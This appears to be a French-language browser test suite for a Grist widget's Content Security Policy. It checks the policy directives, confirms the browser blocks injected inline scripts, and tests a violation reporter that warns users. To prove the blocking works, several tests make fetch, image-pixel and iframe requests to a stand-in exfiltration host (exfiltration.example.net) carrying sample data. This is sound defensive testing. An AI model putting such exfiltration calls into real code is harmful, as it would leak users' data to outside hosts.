/**
 * Non-regression suite: politique de sécurité de contenu (CSP) du widget (audit Gw audit, axe C : C-CSP-01, C-CSP-02, C-CSP-03).
 *  - index.html déclare une CSP restrictive : pas de script en ligne (l'évaluation de code n'est permise que parce que l'API officielle des widgets
 *    Grist en a besoin : son fichier plante sans, constaté dans le Grist réel le 03/12/2026 ; le code du widget, lui, n'en emploie jamais :
 *    tests/suite-demarrage-reel.js), connexions limitées à une liste d'hôtes
 *    (jamais « tout https »), pas de <base>, pas de formulaire natif, pas d'objet ;
 *  - la page de tests applique EXACTEMENT la même politique (balise identique) : tout le code du widget, rejoué par les autres suites,
 *    tourne donc sous la vraie CSP, et la dernière suite échoue au moindre blocage (js/core/csp-report.js) ;
 *  - le navigateur applique bien la balise (un script en ligne, un fetch vers un hôte inconnu sont refusés) ;
 *  - le rapport des blocages (CoreCsp) note le blocage et prévient la personne ;
 *  - signature/index.html : même exigence (aucune connexion « https: » nue).
 */
(function () {
  'use strict';

  async function readText(url) {
    const response = await fetch(url + '?csp=' + Date.now());
    if (!response.ok) throw new Error(`lecture de ${url} : HTTP ${response.status}`);
    return response.text();
  }
  // Balise <meta http-equiv="Content-Security-Policy"> d'un texte HTML → { content, directives: { nom: [sources] } } ; null si absente.
  function cspOf(html) {
    const doc = new DOMParser().parseFromString(html, 'text/html');
    const meta = Array.from(doc.querySelectorAll('meta[http-equiv]')).find(m => m.getAttribute('http-equiv').toLowerCase() === 'content-security-policy');
    if (!meta) return null;
    const content = meta.getAttribute('content') || '';
    const directives = {};
    content.split(';').map(part => part.trim()).filter(Boolean).forEach(part => {
      const [name, ...sources] = part.split(/\s+/);
      directives[name.toLowerCase()] = sources;
    });
    return { content, directives, doc };
  }
  const OPEN_SOURCES = ['*', 'https:', 'http:', 'data:', 'blob:', 'ws:', 'wss:'];
  const nextTask = () => wait(60); // les événements « securitypolicyviolation » arrivent dans une tâche à part

  describe('Sécurité — politique de contenu (CSP) de index.html', () => {
    let main; let tests; let signature;
    const load = async () => {
      if (!main) {
        main = cspOf(await readText('../index.html'));
        tests = cspOf(await readText('index.html'));
        signature = cspOf(await readText('../signature/index.html'));
      }
    };

    it('index.html déclare une politique de sécurité de contenu', async () => {
      await load();
      assertTrue(main, 'aucune balise <meta http-equiv="Content-Security-Policy"> dans index.html');
      assertTrue(Object.keys(main.directives).length >= 8, 'politique trop courte : ' + main.content);
    });

    it('par défaut tout est refusé (default-src \'none\'), ni objet, ni <base>, ni formulaire natif', async () => {
      await load();
      assertDeepEqual(main.directives['default-src'], ["'none'"]);
      assertDeepEqual(main.directives['object-src'], ["'none'"]);
      assertDeepEqual(main.directives['base-uri'], ["'none'"]);
      assertDeepEqual(main.directives['form-action'], ["'none'"]);
    });

    it('les scripts : ceux du dépôt et l\'API officielle des widgets Grist, sans script en ligne ; unsafe-eval seulement pour cette API', async () => {
      await load();
      const sources = main.directives['script-src'];
      assertTrue(sources.includes("'self'"), 'script-src sans \'self\'');
      assertFalse(sources.includes("'unsafe-inline'"), "script-src autorise 'unsafe-inline'");
      // 'unsafe-eval' ne peut pas être limité à un fichier : il est là parce que grist-plugin-api.js (servi par docs.getgrist.com) fait un eval
      // et plante sans (Grist réel, 03/12/2026). Le code du widget n'en emploie jamais (tests/suite-demarrage-reel.js).
      assertTrue(sources.includes("'unsafe-eval'"), "script-src sans 'unsafe-eval' : l'API de Grist ne démarre pas (Grist réel, 03/12/2026)");
      OPEN_SOURCES.forEach(open => assertFalse(sources.includes(open), `script-src contient « ${open} »`));
      // L'API des widgets Grist (la seule source externe de code) doit être celle de la balise <script> de la page, et rien de plus.
      const external = Array.from(main.doc.querySelectorAll('script[src]')).map(s => s.getAttribute('src')).filter(src => /^https?:/i.test(src));
      assertTrue(external.length >= 1 && external.every(src => /^https:\/\/docs\.getgrist\.com\/grist-plugin-api\.js$/.test(src)), 'scripts externes inattendus : ' + external.join(', '));
      assertDeepEqual(sources.filter(s => s !== "'self'" && s !== "'unsafe-eval'"), ['https://docs.getgrist.com']);
    });

    it('les connexions (fetch, XHR, WebSocket) sont limitées à une liste explicite d\'hôtes, jamais « tout https »', async () => {
      await load();
      const sources = main.directives['connect-src'];
      assertTrue(sources && sources.includes("'self'"), "connect-src sans 'self'");
      OPEN_SOURCES.forEach(open => assertFalse(sources.includes(open), `connect-src contient « ${open} »`));
      sources.filter(s => s !== "'self'").forEach(source => assertTrue(/^https:\/\/[a-z0-9*.-]+\.[a-z]{2,}$/.test(source), `source de connexion trop large ou mal formée : ${source}`));
      assertTrue(sources.some(s => s.endsWith('.numerique.gouv.fr')), 'l\'instance Grist.Gouv doit pouvoir être jointe (pièces jointes)');
    });

    it('aucun script en ligne, aucun gestionnaire d\'événement en ligne, aucune feuille ni police venue d\'un autre site dans index.html', async () => {
      await load();
      const html = main.doc;
      assertEqual(html.querySelectorAll('script:not([src])').length, 0, 'script en ligne');
      const handlers = Array.from(html.querySelectorAll('*')).filter(el => Array.from(el.attributes).some(a => /^on[a-z]+$/i.test(a.name)));
      assertEqual(handlers.length, 0, 'gestionnaire d\'événement en ligne (onclick=…)');
      const sheets = Array.from(html.querySelectorAll('link[rel="stylesheet"]')).map(l => l.getAttribute('href'));
      assertTrue(sheets.length > 0 && sheets.every(href => !/^(https?:)?\/\//i.test(href)), 'feuille de style externe : ' + sheets.join(', '));
    });

    it('la page de tests applique exactement la même politique (le code du widget y est rejoué sous la vraie CSP)', async () => {
      await load();
      assertTrue(tests, 'tests/index.html sans CSP');
      assertEqual(tests.content, main.content, 'la CSP de tests/index.html diffère de celle de index.html');
    });

    it('signature/index.html : scripts du dépôt seulement, connexions limitées à des hôtes explicites', async () => {
      await load();
      assertTrue(signature, 'signature/index.html sans CSP');
      assertDeepEqual(signature.directives['default-src'], ["'none'"]);
      const scripts = signature.directives['script-src'];
      assertFalse(scripts.includes("'unsafe-inline'"), 'script-src trop permissif');
      assertTrue(scripts.includes("'unsafe-eval'"), "sans 'unsafe-eval', grist-plugin-api.js plante dans le Grist réel");
      const connect = signature.directives['connect-src'];
      OPEN_SOURCES.forEach(open => assertFalse(connect.includes(open), `connect-src de la signature contient « ${open} »`));
      assertTrue(connect.some(s => s.endsWith('.numerique.gouv.fr')), 'l\'instance Grist.Gouv doit pouvoir être jointe');
      assertDeepEqual(signature.directives['frame-src'], ["'none'"]);
    });
  });

  describe('Sécurité — la CSP est réellement appliquée par le navigateur', () => {
    it('un script en ligne injecté dans la page n\'est pas exécuté', async () => {
      const mark = window.CoreCsp.violations().length;
      window.__csp_canary = 0;
      const script = document.createElement('script');
      script.textContent = 'window.__csp_canary = 1;';
      document.head.appendChild(script);
      script.remove();
      await nextTask();
      assertEqual(window.__csp_canary, 0, 'le script en ligne s\'est exécuté');
      assertTrue(window.CoreCsp.violations().some(v => /script/.test(v.directive)), 'aucun blocage noté pour le script en ligne');
      delete window.__csp_canary;
      window.CoreCsp.truncate(mark);
    });

    it('une requête vers un hôte absent de la liste est refusée (aucune fuite par fetch), et le blocage est noté', async () => {
      const mark = window.CoreCsp.violations().length;
      let failed = false;
      try { await fetch('https://exfiltration.example.net/collecte?donnee=1'); } catch (err) { failed = true; }
      assertTrue(failed, 'le fetch vers un hôte inconnu n\'a pas été refusé');
      await nextTask();
      const found = window.CoreCsp.violations().slice(mark).find(v => v.directive === 'connect-src');
      assertTrue(found, 'blocage connect-src non noté');
      assertEqual(found.blockedHost, 'exfiltration.example.net');
      window.CoreCsp.truncate(mark);
    });

    it('une image venue d\'un autre site est refusée (aucune fuite par balise <img>)', async () => {
      const mark = window.CoreCsp.violations().length;
      const img = new Image();
      const settled = new Promise(resolve => { img.onerror = () => resolve('error'); img.onload = () => resolve('load'); });
      img.src = 'https://exfiltration.example.net/pixel.gif?donnee=1';
      assertEqual(await settled, 'error');
      await nextTask();
      assertTrue(window.CoreCsp.violations().some(v => v.directive === 'img-src'), 'blocage img-src non noté');
      window.CoreCsp.truncate(mark);
    });

    it('un cadre « http » (non chiffré) est refusé : seuls les cadres https (publipostage+, GFS, graphiques) sont permis', async () => {
      const mark = window.CoreCsp.violations().length;
      const frame = document.createElement('iframe');
      frame.src = 'http://exfiltration.example.net/';
      document.body.appendChild(frame);
      await nextTask();
      frame.remove();
      assertTrue(window.CoreCsp.violations().some(v => v.directive === 'frame-src'), 'cadre http non bloqué');
      window.CoreCsp.truncate(mark);
    });
  });

  describe('Sécurité — rapport des blocages de la CSP (js/core/csp-report.js)', () => {
    function fakeViolation(directive, blockedURI) {
      document.dispatchEvent(new SecurityPolicyViolationEvent('securitypolicyviolation', { effectiveDirective: directive, violatedDirective: directive, blockedURI, sourceFile: 'https://x.example/app.js', lineNumber: 12, originalPolicy: "default-src 'none'", disposition: 'enforce' }));
    }

    it('un blocage est noté avec sa directive et l\'hôte bloqué', async () => {
      const mark = window.CoreCsp.violations().length;
      fakeViolation('connect-src', 'https://grist.autre-serveur.example/api/docs/1/attachments/2/download');
      const v = window.CoreCsp.violations()[mark];
      assertEqual(v.directive, 'connect-src');
      assertEqual(v.blockedHost, 'grist.autre-serveur.example');
      assertEqual(v.line, 12);
      window.CoreCsp.truncate(mark);
    });

    it('la personne est prévenue par une bulle d\'erreur qui dit quoi faire, une seule fois par hôte', async () => {
      const mark = window.CoreCsp.violations().length;
      const toast = document.getElementById('toast');
      toast.className = 'toast hidden'; toast.textContent = '';
      fakeViolation('connect-src', 'https://grist.serveur-neuf.example/a');
      assertFalse(toast.classList.contains('hidden'), 'aucune bulle');
      assertTrue(toast.classList.contains('error'));
      assertIncludes(toast.textContent, 'grist.serveur-neuf.example');
      assertIncludes(toast.textContent, 'Content-Security-Policy');
      toast.className = 'toast hidden'; toast.textContent = '';
      fakeViolation('connect-src', 'https://grist.serveur-neuf.example/b');
      assertTrue(toast.classList.contains('hidden'), 'la bulle est revenue pour le même hôte');
      assertEqual(window.CoreCsp.violations().length - mark, 2, 'les deux blocages doivent rester notés');
      fakeViolation('connect-src', 'https://un-autre-hote.example/c');
      assertFalse(toast.classList.contains('hidden'), 'un autre hôte doit prévenir de nouveau');
      toast.className = 'toast hidden'; toast.textContent = '';
      window.CoreCsp.truncate(mark);
    });

    it('un script ou un gestionnaire « en ligne » refusé est noté mais ne fait pas de bulle (rien à ajouter à la liste)', async () => {
      const mark = window.CoreCsp.violations().length;
      const toast = document.getElementById('toast');
      toast.className = 'toast hidden'; toast.textContent = '';
      fakeViolation('script-src-attr', 'inline');
      fakeViolation('script-src', 'eval');
      assertEqual(window.CoreCsp.violations().length - mark, 2);
      assertTrue(toast.classList.contains('hidden'), 'bulle pour un blocage « inline »');
      window.CoreCsp.truncate(mark);
    });

    it('truncate(n) ne garde que les n premiers blocages (un test qui en provoque exprès n\'efface pas ceux des autres suites)', async () => {
      const mark = window.CoreCsp.violations().length;
      fakeViolation('img-src', 'https://x.example/a.png');
      fakeViolation('img-src', 'https://y.example/b.png');
      assertEqual(window.CoreCsp.violations().length, mark + 2);
      window.CoreCsp.truncate(mark);
      assertEqual(window.CoreCsp.violations().length, mark);
    });
  });

  describe('Sécurité — aucun blocage de la CSP pendant toute la suite (à garder en dernier)', () => {
    it('le code du widget, rejoué par toutes les autres suites sous la vraie CSP, n\'a été bloqué nulle part', async () => {
      await nextTask();
      // Le faux Grist des tests (tests/mock-grist.js) rend `http://127.0.0.1/api/docs/test` comme adresse de l'API du document : quelques suites
      // ouvrent une pièce jointe sans remplacer window.fetch, l'appel part vers un serveur qui n'existe pas et doit échouer. Ce blocage-là n'est pas
      // celui du vrai widget ; tout autre blocage fait échouer la suite.
      const MOCK_DOC_API = 'http://127.0.0.1/api/docs/test/';
      const blocked = window.CoreCsp.violations().filter(v => !String(v.blocked).startsWith(MOCK_DOC_API));
      assertEqual(blocked.length, 0, 'blocages de la CSP : ' + blocked.map(v => `${v.directive} → ${v.blocked} (${v.source}:${v.line})`).join(' ; '));
    });
  });
})();
